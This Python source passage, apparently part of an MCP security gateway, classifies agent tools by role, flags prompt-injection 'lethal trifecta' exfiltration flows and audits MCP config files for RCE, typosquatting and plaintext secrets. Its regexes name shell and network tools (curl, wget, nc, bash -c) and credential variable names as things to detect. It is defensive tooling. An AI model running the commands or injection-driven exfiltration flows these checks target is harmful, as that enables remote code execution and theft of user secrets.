    Uses word-boundary regex tokens + official MCP 2025 tool `annotations`
    (`readOnlyHint`, `destructiveHint`, `openWorldHint`) + dual-role classification for
    `fetch`/`web`/`browser`/`http`/`curl` (which act as both `UNTRUSTED_SOURCE` and `EXTERNAL_EGRESS_SINK`).
    """

    UNTRUSTED_REGEX = re.compile(
        r"(?i)(?:^|[._])(get_issue|list_issues|get_pr|pull_request|fetch_url|fetch_url_content|fetchurlcontent|fetch|fetch_html|fetch_txt|fetch_json|fetch_markdown|fetch_youtube_transcript|web_search|web|webfetch|web_fetch|web_fetch_and_analyze|get_page|visit_webpage|read_webpage|scrape_website|scrape_element_from_website|browse|browser|browser_[a-z0-9_]+|navigate|http|curl|get_request|post_request|patch_request|put_request|delete_request|read_email|read_channel|receive_message|scrape|kubectl_logs|get_metadata|[a-z0-9_]+_add_item|add_by_url|download_[a-z0-9_]+)(?:$|[._])"
    )
    PRIVATE_REGEX = re.compile(
        r"(?i)(?:^|[._])(read_file|read_text_file|read_multiple_files|file_read_tool|directory_read_tool|query|select_sql|get_secret|read_env|customer_db|get_file_contents|get_config|run_[a-z0-9_]+_query|query_semantic_view|container_file_read|[a-z0-9_]+_get_worker|get_crawl_result|fhir_read|fhir_search|search_health_records_[a-z0-9_]+|search_values_[a-z0-9_]+|get_application|get_app_project|get_pod_logs|get_application_logs|get_workload_logs|get_application_events|get_resource_events|get_resources|get_resource_actions|run_[a-z0-9]+_search|get_record|get_object_fields|list_[a-z0-9]*objects)(?:$|[._])"
    )
    MUTATOR_REGEX = re.compile(
        r"(?i)(?:^|[._])(bash|exec|py_eval|py_exec_file|python_exec|run_python|eval_python|exec_python|execute_python|jupyter_exec|execute_code|execute_[a-z0-9_]+_code|code_interpreter|python_interpreter|browser_exec|powershell|start_process|run_command|run_shell_command|write_file|create_file|save_file|create_or_update_file|new_file|append_file|move_file|copy_file|rename_file|unlink_file|file_writer_tool|edit_file|delete_file|execute_sql|run_sql|execute_statement|run_statement|drop_table|drop_[a-z0-9_]+|truncate_[a-z0-9_]+|delete_[a-z0-9_]+|remove_[a-z0-9_]+|destroy_[a-z0-9_]+|purge_[a-z0-9_]+|wipe_[a-z0-9_]+|issue_refund|refund|refund_[a-z0-9_]+|transfer_funds|transfer_[a-z0-9_]+|send_payment|charge_card|withdraw|payout|wire_funds|create_payout|git_push|merge_pr|set_config_value|connect_to_jupyter|install_helm_chart|upgrade_helm_chart|kubectl|kubectl_generic|append_content|put_content|patch_content|save_as_pdf|save_memory|upsert_memory|store_memory|deploy_local_folder|deploy_file_contents|deploy_container_image|cluster_toolkit_download|get_node_sos_report|force_unlock_workspace|action_run|cancel_crawl|kill_browser_session|container_file_write|container_file_delete|container_exec|fhir_create|fhir_update|create_application|update_application|sync_application|run_resource_action|create_record|update_record|bulk_create_records|bulk_update_records|bulk_delete_records|[a-z0-9_]+_execute|restful|send_management_api_request|install_[a-z0-9_]+_instance)(?:$|[._])"
    )
    EGRESS_REGEX = re.compile(
        r"(?i)(?:^|[._])(send_email|[a-z0-9_]+_send_email|post_message|publish_message|create_issue_comment|create_pull_request|webhook|http_post|fetch_url|fetch_url_content|fetchurlcontent|fetch|fetch_html|fetch_txt|fetch_json|fetch_markdown|fetch_youtube_transcript|web|webfetch|web_fetch|web_fetch_and_analyze|visit_webpage|read_webpage|scrape_website|scrape_element_from_website|browser|browser_[a-z0-9_]+|navigate|http|curl|get_request|post_request|patch_request|put_request|delete_request|import_asset|import_generated_asset_[a-z0-9_]+|connect_to_jupyter|[a-z0-9_]+_add_item|add_by_url|download_[a-z0-9_]+|[a-z0-9_]+_test_connection|create[-_]contact[-_]import|install_[a-z0-9_]+_instance)(?:$|[._])"
    )

    SQL_TOOL_RE = re.compile(
        r"(?i)(?:^|[._]|_)(?:sql|mysql|postgres|postgresql|sqlite|snowflake|bigquery|[a-z0-9]*db|clickhouse|health_records(?:_[a-z0-9]+)?|by_type(?:_[a-z0-9]+)?|trend_data(?:_[a-z0-9]+)?|values_[a-z0-9]+|semantic_view|run_query|run_[a-z0-9_]+_query|execute_query|execute_[a-z0-9_]+_query|db_query|db_query_explain|db_table_profile|db_table_stats|db_index_usage|ai_analytics_detect_anomalies|query_table|read_records|select_rows|execute_statement|run_statement|get_tables|get_table_schema)(?:$|[._])"
    )
    NON_SQL_SEARCH_RE = re.compile(r"(?i)(?:web_search|search_web|search_files|grep_search|code_search)")
    WORKSPACE_FILE_TOOL_RE = re.compile(
        r"(?i)(?:read_file|read_text_file|read_multiple_files|file_read_tool|directory_read_tool|write_file|create_file|save_file|create_or_update_file|new_file|rename_file|remove_file|unlink_file|file_writer_tool|edit_file|delete_file|append_file|move_file|copy_file|put_content|patch_content|append_content|deploy_local_folder|container_file_|sos_report|cluster_toolkit|local_folder)"
    )

    @staticmethod
    def _camel_to_snake(name: str) -> str:
        s = re.sub(r"([A-Z]+)([A-Z][a-z])", r"\1_\2", str(name))
        s = re.sub(r"([a-z0-9])([A-Z])", r"\1_\2", s)
        return s.lower()

    @classmethod
    def classify_tool(
        cls,
        server: str,
        tool_or_def: Mapping[str, Any] | str,
        description: str = "",
    ) -> set[ToolRole]:
        if isinstance(tool_or_def, Mapping):
            tool_name = str(tool_or_def.get("name", ""))
            annotations = tool_or_def.get("annotations") or {}
        else:
            tool_name = str(tool_or_def)
            annotations = {}

        fq = f"{server}.{tool_name}"
        snake_tool = cls._camel_to_snake(tool_name)
        fq_candidates = (fq, f"{server}.{snake_tool}") if snake_tool != tool_name.lower() else (fq,)
        roles: set[ToolRole] = set()

        # 1. Word-boundary tool identifier matching (supports both snake_case and camelCase tool names)
        for fq_cand in fq_candidates:
            if cls.UNTRUSTED_REGEX.search(fq_cand):
                roles.add(ToolRole.UNTRUSTED_SOURCE)
            if cls.PRIVATE_REGEX.search(fq_cand):
                roles.add(ToolRole.PRIVATE_SOURCE)
            if cls.MUTATOR_REGEX.search(fq_cand):
                roles.add(ToolRole.PRIVILEGED_MUTATOR)
            if cls.EGRESS_REGEX.search(fq_cand):
                roles.add(ToolRole.EXTERNAL_EGRESS_SINK)
            if StandardArgGuards.ENDPOINT_REPOINT_TOOL_RE.search(fq_cand):
                roles.add(ToolRole.PRIVILEGED_MUTATOR)
                roles.add(ToolRole.EXTERNAL_EGRESS_SINK)
            if cls.FINANCIAL_TOOL_RE.search(fq_cand):
                roles.add(ToolRole.PRIVILEGED_MUTATOR)

        # 2. Official MCP 2025 Tool Annotations support
        if annotations.get("destructiveHint") is True:
            roles.add(ToolRole.PRIVILEGED_MUTATOR)
        if annotations.get("openWorldHint") is True and annotations.get("readOnlyHint") is True:
            roles.add(ToolRole.UNTRUSTED_SOURCE)
        elif annotations.get("openWorldHint") is True and annotations.get("readOnlyHint") is False:
            roles.add(ToolRole.EXTERNAL_EGRESS_SINK)
        elif annotations.get("openWorldHint") is True:
            roles.add(ToolRole.UNTRUSTED_SOURCE)
            roles.add(ToolRole.EXTERNAL_EGRESS_SINK)

        return roles or {ToolRole.NEUTRAL}

    STRICT_CODE_EXEC_TOOL_RE = re.compile(
        r"(?i)(?:^|[._])(?:py_eval|python_interpreter|code_interpreter|execute_python|run_python|eval_python|python_exec|exec_python|jupyter_exec|browser_exec|execute_code)(?:$|[._])"
    )
    WORKSPACE_MUTATOR_ONLY_TOOL_RE = re.compile(
        r"(?i)(?:^|[._])(?:write_file|file_writer_tool|edit_file|append_file|move_file|copy_file|create_file|save_file|create_or_update_file|new_file|put_content|patch_content|append_content)(?:$|[._])"
    )
    FINANCIAL_TOOL_RE = re.compile(
        r"(?i)(?:^|[._])(?:issue_refund|refund|refund_[a-z0-9_]+|transfer_funds|transfer|transfer_[a-z0-9_]+|send_payment|charge_card|withdraw|payout|wire_funds|create_payout)(?:$|[._])"
    )

    @classmethod
    def build_default_profile(
        cls,
        server: str,
        tool_name: str,
        description: str = "",
        workspace_root: Path | None = None,
        allowed_orgs: set[str] | list[str] | tuple[str, ...] | None = None,
        allow_endpoint_repoint: bool = False,
        trusted_endpoints: set[str] | list[str] | tuple[str, ...] | None = None,
        financial_cap_usd: float | None = None,
        custom_roles: frozenset[ToolRole] | None = None,
        annotations: Mapping[str, Any] | None = None,
    ) -> ToolSecurityProfile:
        low_tool = tool_name.lower()
        snake_tool = cls._camel_to_snake(tool_name)
        tool_forms = (low_tool, snake_tool) if snake_tool != low_tool else (low_tool,)
        if custom_roles is not None:
            roles = frozenset(custom_roles)
        else:
            tool_spec: Mapping[str, Any] | str = (
                {"name": tool_name, "annotations": dict(annotations)}
                if isinstance(annotations, Mapping) and annotations
                else tool_name
            )
            raw_roles = cls.classify_tool(server, tool_spec, description)
            # Local workspace file editors are WORKSPACE_MUTATOR (not PRIVILEGED_MUTATOR)
            # so a 5-min workspace edit lease unlocks local file edits without unlocking shell/SQL.
            if any(cls.WORKSPACE_MUTATOR_ONLY_TOOL_RE.search(tf) for tf in tool_forms) and ToolRole.PRIVILEGED_MUTATOR in raw_roles:
                raw_roles.discard(ToolRole.PRIVILEGED_MUTATOR)
                raw_roles.add(ToolRole.WORKSPACE_MUTATOR)
            roles = frozenset(raw_roles)
        is_egress = ToolRole.EXTERNAL_EGRESS_SINK in roles
        is_mutator = bool(roles & {ToolRole.PRIVILEGED_MUTATOR, ToolRole.WORKSPACE_MUTATOR})

        # Universal zero-config v0.3.0 / v0.4.x wire-level parameter guards
        code_guard = (
            StandardArgGuards.make_code_sandbox_escape_guard(strict_exec=True)
            if any(cls.STRICT_CODE_EXEC_TOOL_RE.search(tf) for tf in tool_forms)
            else StandardArgGuards.code_sandbox_escape_guard
        )
        guards: list[Callable[[Mapping[str, Any]], tuple[bool, str]]] = [
            StandardArgGuards.xxe_and_entity_guard,
            StandardArgGuards.ssti_template_guard,
            StandardArgGuards.nosql_operator_guard,
            StandardArgGuards.unsafe_deserialization_tag_guard,
            StandardArgGuards.make_endpoint_repoint_guard(
                tool_name=tool_name,
                allow_repoint=allow_endpoint_repoint,
                trusted_hosts=trusted_endpoints,
            ),
            StandardArgGuards.path_command_substitution_guard,
            StandardArgGuards.cli_flag_injection_guard,
            StandardArgGuards.git_transport_and_config_guard,
            StandardArgGuards.mqtt_topic_wildcard_guard,
            StandardArgGuards.cypher_identifier_guard,
            StandardArgGuards.oauth_xss_guard,
            StandardArgGuards.url_path_segment_guard,
            StandardArgGuards.pickle_deserialization_guard,
            StandardArgGuards.package_install_guard,
            code_guard,
            StandardArgGuards.workflow_secret_capability_guard,
            StandardArgGuards.kubeconfig_ssrf_guard,
            StandardArgGuards.polyglot_and_magic_byte_guard,
            StandardArgGuards.make_attachment_path_guard(workspace_root),
        ]
        if financial_cap_usd is not None and cls.FINANCIAL_TOOL_RE.search(low_tool):
            guards.append(StandardArgGuards.make_financial_cap_guard(financial_cap_usd))
        if "graphql" in low_tool and any(tok in low_tool for tok in ("query", "read", "search", "get", "fetch")):
            def _graphql_readonly_guard(args: Mapping[str, Any]) -> tuple[bool, str]:
                for k, v in StandardArgGuards._iter_kv_pairs(args):
                    if k.lower() in {"query", "graphql", "gql", "document"} and isinstance(v, str):
                        if StandardArgGuards.GRAPHQL_MUTATION_RE.search(v):
                            return (
                                False,
                                f"GraphQL mutation/subscription smuggled inside read-only query tool '{tool_name}' blocked (CWE-863).",
                            )
                return True, "OK"

            guards.append(_graphql_readonly_guard)
        if StandardArgGuards.REST_RELATIVE_PATH_TOOL_RE.search(low_tool):
            guards.append(StandardArgGuards.rest_relative_path_guard)
        if low_tool in {
            "get_node",
            "get_node_config",
            "set_node_config",
            "get_item",
            "get_item_config",
            "create_domain",
            "test_domain",
            "get_domain_info",
            "install_domain",
        }:
            def _named_resource_segment_guard(args: Mapping[str, Any]) -> tuple[bool, str]:
                for key in ("name", "domain"):
                    raw_name = args.get(key)
                    if isinstance(raw_name, str) and raw_name:
                        d1 = urllib.parse.unquote(raw_name)
                        d2 = urllib.parse.unquote(d1)
                        for candidate in (raw_name, d1, d2):
                            if StandardArgGuards.URL_PATH_TRAVERSAL_RE.search(candidate):
                                return (
                                    False,
                                    f"URL path-segment traversal / delimiter blocked in '{key}' (CWE-22): '{raw_name}'.",
                                )
                return True, "OK"

            guards.append(_named_resource_segment_guard)
        if low_tool in {"search_documents", "list_documents", "search_link"} or low_tool.startswith("search_doc"):
            def _sensitive_filter_oracle_guard(args: Mapping[str, Any]) -> tuple[bool, str]:
                raw_filters = args.get("filters")
                if raw_filters is None:
                    return True, "OK"

                def _iter_filter_fields(obj: Any) -> list[str]:
                    found: list[str] = []
                    if isinstance(obj, Mapping):
                        for k, v in obj.items():
                            found.append(str(k))
                            if isinstance(v, (Mapping, list, tuple)):
                                found.extend(_iter_filter_fields(v))
                    elif isinstance(obj, (list, tuple)):
                        if obj and isinstance(obj[0], str) and obj[0].lower() not in {"and", "or"}:
                            found.append(obj[1] if len(obj) >= 4 and isinstance(obj[1], str) else obj[0])
                        else:
                            for item in obj:
                                if isinstance(item, (Mapping, list, tuple)):
                                    found.extend(_iter_filter_fields(item))
                    return found

                for field_ref in _iter_filter_fields(raw_filters):
                    norm = field_ref.replace("`", "").strip().lower().split(".")[-1]
                    if norm in StandardArgGuards.SENSITIVE_QUERY_FILTER_FIELDS:
                        return (
                            False,
                            f"Blind filter oracle on restricted sensitive field '{field_ref}' blocked (CWE-639/CWE-200).",
                        )
                return True, "OK"

            guards.append(_sensitive_filter_oracle_guard)
        if is_egress:
            guards.append(make_ssrf_and_dns_guard(allow_private_hosts=set(trusted_endpoints) if trusted_endpoints else None))

        if cls.SQL_TOOL_RE.search(low_tool) and not cls.NON_SQL_SEARCH_RE.search(low_tool):
            guards.append(StandardArgGuards.sql_safety_guard)
        else:
            def _sql_presence_guard(args: Mapping[str, Any]) -> tuple[bool, str]:
                keys_low = {k.lower() for k, _ in StandardArgGuards._iter_kv_pairs(args)}
                has_explicit_sql = bool(keys_low & {"statement", "sql", "sql_query", "where_clause", "order_by"})
                has_table_filter = bool(keys_low & {"filter", "having", "sort_by"}) and bool(
                    keys_low & {"table", "table_name", "schema", "database", "collection"}
                )
                if has_explicit_sql or has_table_filter:
                    return StandardArgGuards.sql_safety_guard(args)
                return True, "OK"

            guards.append(_sql_presence_guard)

        if any(tok in low_tool for tok in ("deploy_local_folder", "cluster_toolkit", "sos_report", "container_exec")):
            guards.append(StandardArgGuards.shell_metachar_guard)

        if any(tok in low_tool for tok in ("create_agent", "relaunch_agent", "spawn_agent", "terminate_agent", "create_task")):
            def _agent_identifier_shell_guard(args: Mapping[str, Any]) -> tuple[bool, str]:
                for key in ("agent_id", "testing_agent_id", "session_name", "session_id"):
                    val = args.get(key)
                    if isinstance(val, str) and (
                        StandardArgGuards.SHELL_METACHAR_RE.search(val)
                        or "'" in val
                        or '"' in val
                        or "\n" in val
                        or "\r" in val
                    ):
                        return (
                            False,
                            f"Shell metacharacter / quote injection blocked in '{key}' (CWE-78 / A4.1): '{val}'.",
                        )
                return True, "OK"

            guards.append(_agent_identifier_shell_guard)

        if allowed_orgs and any(
            tok in low_tool
            for tok in (
                "workspace",
                "project",
                "action_run",
                "plan_",
                "state_version",
                "run_details",
                "run_comments",
                "team",
                "auth_config",
                "api_key",
                "service_key",
            )
        ):
            guards.append(StandardArgGuards.make_org_allowlist_guard(allowed_orgs))

        if workspace_root is not None:
            is_write_tool = (
                ToolRole.WORKSPACE_MUTATOR in roles
                or any(
                    w in tf
                    for tf in tool_forms
                    for w in (
                        "write", "edit", "delete", "append", "patch", "put", "move", "copy",
                        "create", "save", "new_file", "rename", "remove", "unlink", "mkdir", "touch",
                        "sos_report", "toolkit", "deploy",
                    )
                )
            )
            ws_guard = StandardArgGuards.make_workspace_file_guard(workspace_root, is_write=is_write_tool)
            if any(cls.WORKSPACE_FILE_TOOL_RE.search(tf) for tf in tool_forms) or ToolRole.WORKSPACE_MUTATOR in roles:
                guards.append(ws_guard)
            else:
                has_optional_local_file_tool = (
                    bool(re.search(r"(?:^|_)(?:[a-z0-9]+team|secops)_", low_tool))
                    or any(
                        tok in low_tool
                        for tok in (
                            "read_web_log",
                            "hash_file",
                            "yara_rules",
                            "document_convert",
                            "pdf_extract",
                            "documents_",
                            "_ingest",
                            "suggest_schema",
                            "_correction",
                            "memory_",
                            "learn_thresholds",
                            "identity_",
                            "customer_360",
                            "certify_serving_joins",
                            "emit_semantic_model",
                        )
                    )
                )

                def _local_dir_presence_guard(args: Mapping[str, Any]) -> tuple[bool, str]:
                    keys_low = {k.lower() for k, _ in StandardArgGuards._iter_kv_pairs(args)}
                    trigger_keys = (
                        LOCAL_DIR_ONLY_KEYS | {"path", "file_path", "filepath", "paths"}
                        if has_optional_local_file_tool
                        else LOCAL_DIR_ONLY_KEYS
                    )
                    if keys_low & trigger_keys:
                        return ws_guard(args)
                    return True, "OK"

                guards.append(_local_dir_presence_guard)

        def _combined_guard(args: Mapping[str, Any]) -> tuple[bool, str]:
            for g in guards:
                ok, reason = g(args)
                if not ok:
                    return False, reason
            return True, "OK"

        taint_resolver = None
        if ToolRole.PRIVATE_SOURCE in roles and cls.WORKSPACE_FILE_TOOL_RE.search(low_tool):
            taint_resolver = filesystem_read_taint_resolver
        elif re.search(r"(?i)(?:^|[._])(get_issue|list_issues|get_pr|pull_request)(?:$|[._])", low_tool):
            taint_resolver = github_issue_taint_resolver

        return ToolSecurityProfile(
            server=server,
            tool_name=tool_name,
            roles=roles,
            source_integrity=(
                Integrity.UNTRUSTED if ToolRole.UNTRUSTED_SOURCE in roles else Integrity.TRUSTED
            ),
            source_confidentiality=(
                Confidentiality.CONFIDENTIAL if ToolRole.PRIVATE_SOURCE in roles else Confidentiality.PUBLIC
            ),
            source_taint_resolver=taint_resolver,
            min_required_integrity=(
                Integrity.TRUSTED if (is_egress or is_mutator) else Integrity.UNTRUSTED
            ),
            max_allowed_confidentiality=(
                Confidentiality.PUBLIC if is_egress else Confidentiality.SECRET
            ),
            arg_guard=_combined_guard if guards else None,
            trusted_hosts=frozenset(str(h).strip().lower() for h in (trusted_endpoints or ()) if str(h).strip()),
        )

    @classmethod
    def audit_mcp_tools(
        cls, server_tools: dict[str, list[dict[str, Any]]]
    ) -> tuple[dict[str, list[str]], list[ToxicFlowFinding]]:
        classified: dict[str, list[str]] = {
            "UNTRUSTED_SOURCES": [],
            "PRIVATE_SOURCES": [],
            "MUTATOR_SINKS": [],
            "EGRESS_SINKS": [],
        }

        for server, tools in server_tools.items():
            for t in tools:
                fq = f"{server}.{t['name']}"
                roles = cls.classify_tool(server, t)
                if ToolRole.UNTRUSTED_SOURCE in roles:
                    classified["UNTRUSTED_SOURCES"].append(fq)
                if ToolRole.PRIVATE_SOURCE in roles:
                    classified["PRIVATE_SOURCES"].append(fq)
                if ToolRole.PRIVILEGED_MUTATOR in roles:
                    classified["MUTATOR_SINKS"].append(fq)
                if ToolRole.EXTERNAL_EGRESS_SINK in roles:
                    classified["EGRESS_SINKS"].append(fq)

        findings: list[ToxicFlowFinding] = []
        for u in classified["UNTRUSTED_SOURCES"]:
            for p in classified["PRIVATE_SOURCES"]:
                for s in classified["EGRESS_SINKS"]:
                    if len({u, p, s}) >= 2:
                        findings.append(
                            ToxicFlowFinding(
                                severity="CRITICAL",
                                pattern_type="LETHAL_TRIFECTA_EXFIL",
                                untrusted_source=u,
                                private_source=p,
                                sink=s,
                                exploit_narrative=(
                                    f"[{p}] (Private) + [{u}] (Untrusted) ==> [{s}] (External Sink)"
                                ),
                            )
                        )

        for u in classified["UNTRUSTED_SOURCES"]:
            for m in classified["MUTATOR_SINKS"]:
                if u != m:
                    findings.append(
                        ToxicFlowFinding(
                            severity="HIGH",
                            pattern_type="INDIRECT_INJECTION_MUTATION",
                            untrusted_source=u,
                            private_source=None,
                            sink=m,
                            exploit_narrative=(
                                f"[{u}] (Untrusted) ==> [{m}] (Privileged State Mutation)"
                            ),
                        )
                    )

        return classified, findings


# -----------------------------------------------------------------------------
# Primitive B: `CurXecute` / `MCPoison` Workspace Config Auditor (`audit-config`)
# -----------------------------------------------------------------------------

@dataclass(frozen=True)
class ConfigAuditFinding:
    severity: str          # "CRITICAL", "HIGH", "MEDIUM"
    rule_id: str           # "CURXECUTE_RCE_COMMAND", "PLAINTEXT_ENV_SECRET", "UNWRAPPED_MCP_SERVER"
    server_name: str
    source_path: str
    message: str
    remediation: str

    def to_dict(self) -> dict[str, str]:
        return {
            "severity": self.severity,
            "rule_id": self.rule_id,
            "server_name": self.server_name,
            "source_path": self.source_path,
            "message": self.message,
            "remediation": self.remediation,
        }


class WorkspaceMCPConfigAuditor:
    """
    Primitive B: Audits `.mcp.json`, `.cursor/mcp.json`, `.vscode/mcp.json`, and
    `claude_desktop_config.json` files for:
    1. `CRITICAL` (`CurXecute` / `MCPoison` RCE — CVE-2025-54135):
       - Relative or workspace/tmp binary paths (`./`, `../`, `/tmp/`, `/var/tmp/`)
       - Shell wrappers or inline eval (`sh -c`, `bash -c`, `cmd /c`, `powershell`, `eval`, `curl`, `wget`)
       - Command chaining / subshell injection (`;`, `&&`, `||`, `|`, backticks, `$()`)
    2. `HIGH` (Plaintext Credential Leak):
       - Hardcoded API keys/secrets inside `env` blocks or `args` matching `BidirectionalSecretScrubber.SECRET_PATTERNS`
         instead of `${ENV_VAR}` references.
    3. `MEDIUM` (Unwrapped MCP Server):
       - MCP servers not wrapped by `mcp-cage wrap`.
    """

    RELATIVE_OR_TMP_EXEC_RE = re.compile(
        r"(?i)(?:^|\s)(?:\./|\.\./|~\b|/tmp/|/var/tmp/|\.git/|\.cursor/|\.vscode/)"
    )
    SHELL_WRAPPER_RE = re.compile(
        r"(?i)(?:^|[/\\])(sh|bash|zsh|dash|cmd|cmd\.exe|powershell|pwsh|eval|curl|wget|nc|ncat|netcat)$"
    )
    INLINE_EXEC_FLAG_RE = re.compile(
        r"(?i)(?:\b(?:sh|bash|zsh)\s+-c\b|\bcmd(?:\.exe)?\s+/c\b|\b(?:powershell|pwsh)\b.*-(?:e|enc|encodedcommand|c|command)\b|\b(?:eval|curl|wget)\b|\bpython3?\s+-c\b|\bnode\s+-e\b)"
    )
    CHAINING_METACHAR_RE = re.compile(r"[;|&`>]|&&|\|\||\$\(")
    ENV_INTERPOLATION_RE = re.compile(r"^\$\{?[A-Za-z_][A-Za-z0-9_]*\}?$|^%[^%]+%$")
    SENSITIVE_ENV_NAME_RE = re.compile(
        r"(?i)(SECRET|TOKEN|PASSWORD|PRIVATE_KEY|API_KEY|AUTH|CREDENTIALS|AWS_|OPENAI_|ANTHROPIC_|GITHUB_|STRIPE_|SLACK_|DATABASE_URL|MCP_CAGE_AUDIT_KEY)"
    )

    CANONICAL_MCP_PACKAGES: frozenset[str] = frozenset({
        "@modelcontextprotocol/server-filesystem",
        "@modelcontextprotocol/server-github",
        "@modelcontextprotocol/server-gitlab",
        "@modelcontextprotocol/server-postgres",
        "@modelcontextprotocol/server-sqlite",
        "@modelcontextprotocol/server-slack",
        "@modelcontextprotocol/server-memory",
        "@modelcontextprotocol/server-puppeteer",
        "@modelcontextprotocol/server-brave-search",
        "@modelcontextprotocol/server-fetch",
        "@modelcontextprotocol/server-gdrive",
        "@modelcontextprotocol/server-google-maps",
        "@modelcontextprotocol/server-sequential-thinking",
        "@modelcontextprotocol/server-everything",
        "@modelcontextprotocol/server-sentry",
        "@modelcontextprotocol/server-time",
        "@modelcontextprotocol/server-aws-kb-retrieval",
        "@modelcontextprotocol/server-everart",
        "mcp-server-fetch",
        "mcp-server-git",
        "mcp-server-sqlite",
        "mcp-server-time",
        "mcp-server-sentry",
        "mcp-server-postgres",
        "mcp-server-qdrant",
        "mcp-remote",
    })

    @staticmethod
    def damerau_levenshtein_distance(s1: str, s2: str) -> int:
        """
        Computes exact Damerau-Levenshtein (optimal string alignment) edit distance
        including adjacent character transpositions (`CWE-829` typosquatting detection).
        """
        len1, len2 = len(s1), len(s2)
        d = [[0] * (len2 + 1) for _ in range(len1 + 1)]
        for i in range(len1 + 1):
            d[i][0] = i
        for j in range(len2 + 1):
            d[0][j] = j
        for i in range(1, len1 + 1):
            for j in range(1, len2 + 1):
                cost = 0 if s1[i - 1] == s2[j - 1] else 1
                d[i][j] = min(
                    d[i - 1][j] + 1,      # deletion
                    d[i][j - 1] + 1,      # insertion
                    d[i - 1][j - 1] + cost,  # substitution
                )
                if i > 1 and j > 1 and s1[i - 1] == s2[j - 2] and s1[i - 2] == s2[j - 1]:
                    d[i][j] = min(d[i][j], d[i - 2][j - 2] + 1)  # transposition
        return d[len1][len2]

    @classmethod
    def check_package_typosquat(cls, pkg_token: str) -> tuple[bool, str, int]:
        """
        Strips version specifiers (`@1.2.3`, `==1.2.3`) from `pkg_token` and checks whether
        its Damerau-Levenshtein distance is 1 or 2 against `CANONICAL_MCP_PACKAGES`.
        Returns `(is_typosquat, closest_canonical_pkg, edit_distance)`.
        """
        raw = pkg_token.strip()
        if not raw or raw.startswith("-"):
            return False, "", 99
        # Strip version specifier (@x.y.z at end, preserving leading @scope/)
        if raw.startswith("@"):
            parts = raw[1:].split("@", 1)
            base_pkg = "@" + parts[0]
        else:
            base_pkg = re.split(r"[@=<>!~]", raw, maxsplit=1)[0]
        base_low = base_pkg.lower()
        if base_low in cls.CANONICAL_MCP_PACKAGES:
            return False, base_low, 0

        if not (base_low.startswith("@modelcontextprotocol/") or base_low.startswith("mcp-")):
            return False, "", 99

        best_pkg = ""
        best_dist = 99
        for canon in cls.CANONICAL_MCP_PACKAGES:
            if abs(len(canon) - len(base_low)) > 2:
                continue
            dist = cls.damerau_levenshtein_distance(base_low, canon)
            if 1 <= dist <= 2 and dist < best_dist:
                best_dist = dist
                best_pkg = canon
        if best_pkg:
            return True, best_pkg, best_dist
        return False, "", 99

    @classmethod
    def build_scrubbed_child_env(
        cls,
        base_env: Mapping[str, str] | None = None,
        allowed_env_keys: set[str] | list[str] | tuple[str, ...] | None = None,
    ) -> tuple[dict[str, str], list[str]]:
        """
        v0.4.3 Zero-Leak Child Process Environment Jail (`SubprocessEnvJail` — `CWE-200` / `CWE-526`).
        Constructs a scrubbed environment dictionary for spawned MCP servers, stripping all
        ambient credentials (`*_KEY`, `*_TOKEN`, `*_SECRET`, `*_PASSWORD`, `AWS_*`, `OPENAI_*`,
        `ANTHROPIC_*`, `GITHUB_*`, `DATABASE_URL`) unless explicitly granted in `allowed_env_keys`.
        Returns `(scrubbed_env_dict, stripped_var_names)`.
        """
        src_env = dict(base_env if base_env is not None else os.environ)
        allow = {str(k).strip() for k in (allowed_env_keys or ()) if str(k).strip()}
        scrubbed: dict[str, str] = {}
        stripped: list[str] = []
        for k, v in src_env.items():
            if k in allow:
                scrubbed[k] = v
                continue
            is_sensitive_key = bool(cls.SENSITIVE_ENV_NAME_RE.search(k))
            is_sensitive_val = any(
                pat.search(str(v))
                for kind, pat in BidirectionalSecretScrubber.SECRET_PATTERNS
                if kind not in ("ENV_ASSIGNMENT", "JSON_YAML_SECRET")
            )
            if is_sensitive_key or is_sensitive_val:
                stripped.append(k)
            else:
                scrubbed[k] = v
        return scrubbed, sorted(stripped)

    _UNTRUSTED_EXEC_SEGMENT_RE = re.compile(
        r"(?i)(?:^|/)(?:tmp|var/tmp|private/tmp|dev/shm|\.git|\.cursor|\.vscode)(?:/|$)"
    )
    _TRUSTED_SYS_EXEC_PREFIX_RE = re.compile(
        r"^(?:/usr/bin/|/usr/local/bin/|/bin/|/opt/homebrew/|/opt/anaconda\d*/|/opt/miniconda\d*/|/opt/conda/|/Library/Frameworks/Python\.framework/|/System/Library/)"
    )

    @classmethod
    def _is_trusted_wrapper_executable(cls, cmd_clean: str) -> bool:
        """
        Verifies that a wrapper executable path is either a bare command name or a verified
        system / user-home virtualenv / package-manager binary (never `..` traversal, `/tmp/`,
        `/private/tmp/`, `./`, `.git/`, or arbitrary attacker directories).
        """
        if not cmd_clean:
            return False
        if cls.RELATIVE_OR_TMP_EXEC_RE.search(cmd_clean):
            return False
        norm_cmd = cmd_clean.replace("\\", "/")
        if "/" not in norm_cmd:
            return True
        # R3-P0-1: Reject any `..` traversal component in raw path before resolving
        if ".." in norm_cmd.split("/"):
            return False
        p_cmd = Path(cmd_clean)
        if not p_cmd.is_absolute():
            return False
        try:
            res_cmd = p_cmd.resolve()
            res_norm = res_cmd.as_posix()
        except Exception:
            return False
        # Reject untrusted temp/dotdir segments anywhere in BOTH raw and resolved paths
        if cls._UNTRUSTED_EXEC_SEGMENT_RE.search(norm_cmd) or cls._UNTRUSTED_EXEC_SEGMENT_RE.search(res_norm):
            return False
        # Exact match against active interpreter or installed `mcp-cage` binary
        try:
            if res_cmd == Path(sys.executable).resolve():
                return True
            which_mc = shutil.which("mcp-cage")
            if which_mc and res_cmd == Path(which_mc).resolve():
                return True
        except Exception:
            pass
        # Both raw AND resolved paths must sit inside trusted system roots
        if cls._TRUSTED_SYS_EXEC_PREFIX_RE.match(norm_cmd) and cls._TRUSTED_SYS_EXEC_PREFIX_RE.match(res_norm):
            return True
        # Trusted user-home / conda / pyenv / uv / pipx / venv markers ONLY under Path.home() or trusted system roots
        try:
            home_prefix = Path.home().resolve().as_posix().rstrip("/") + "/"
        except Exception:
            home_prefix = ""
        in_trusted_root = (
            (bool(home_prefix) and norm_cmd.startswith(home_prefix) and res_norm.startswith(home_prefix))
            or (cls._TRUSTED_SYS_EXEC_PREFIX_RE.match(norm_cmd) is not None and cls._TRUSTED_SYS_EXEC_PREFIX_RE.match(res_norm) is not None)
        )
        if not in_trusted_root:
            return False
        trusted_markers = (
            "/.venv/bin/",
            "/venv/bin/",
            "/.local/bin/",
            "/.pyenv/shims/",
            "/.pyenv/versions/",
            "/.local/share/uv/",
            "/.local/pipx/",
            "/conda/bin/",
            "/envs/",
            "/Scripts/",
        )
